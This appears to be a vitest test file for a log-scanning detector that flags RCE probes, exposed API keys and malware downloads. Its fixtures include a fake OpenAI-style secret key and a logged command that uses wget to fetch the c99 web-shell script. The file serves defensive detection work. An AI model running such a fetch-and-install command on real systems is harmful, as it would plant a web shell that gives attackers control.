import { describe, it, expect } from 'vitest';
import { compilePatterns, matchLine } from '../../src/detection/matcher.js';
import { BUILTIN_PATTERNS } from '../../src/detection/patterns.js';

describe('compilePatterns', () => {
  it('compiles one composite regex per category', () => {
    const compiled = compilePatterns(BUILTIN_PATTERNS);
    const categories = Object.keys(compiled);
    expect(categories).toContain('rce_probe');
    expect(categories).toContain('secret_exposure');
  });
});

describe('matchLine', () => {
  const compiled = compilePatterns(BUILTIN_PATTERNS);

  it('matches a VULN_ token under rce_probe', () => {
    const hits = matchLine('VULN_847291 probe received on /api/search', compiled, BUILTIN_PATTERNS);
    expect(hits.map((h) => h.id)).toContain('rce_vuln_token');
  });

  it('matches an OpenAI key only when context check passes (high entropy)', () => {
    const hitGoodKey = matchLine(
      'using key: sk-ABCdef123GHIjkl456MNOpqr789STU',
      compiled,
      BUILTIN_PATTERNS,
    );
    expect(hitGoodKey.map((h) => h.id)).toContain('secret_openai');

    // Low-entropy junk matching sk- prefix but failing entropy check
    const hitLowEntropy = matchLine('sk-aaaaaaaaaaaaaaaaaaaa', compiled, BUILTIN_PATTERNS);
    expect(hitLowEntropy.map((h) => h.id)).not.toContain('secret_openai');
  });

  it('returns multiple matches when multiple IOCs hit the same line', () => {
    const hits = matchLine(
      'Command failed: wget http://archive.org/download/c99.sh',
      compiled,
      BUILTIN_PATTERNS,
    );
    const ids = hits.map((h) => h.id);
    expect(ids).toContain('rce_cmd_failed');
    expect(ids).toContain('malware_cdn');
  });

  it('ignores benign lines', () => {
    const hits = matchLine('GET /api/health 200 12ms', compiled, BUILTIN_PATTERNS);
    expect(hits).toHaveLength(0);
  });
});
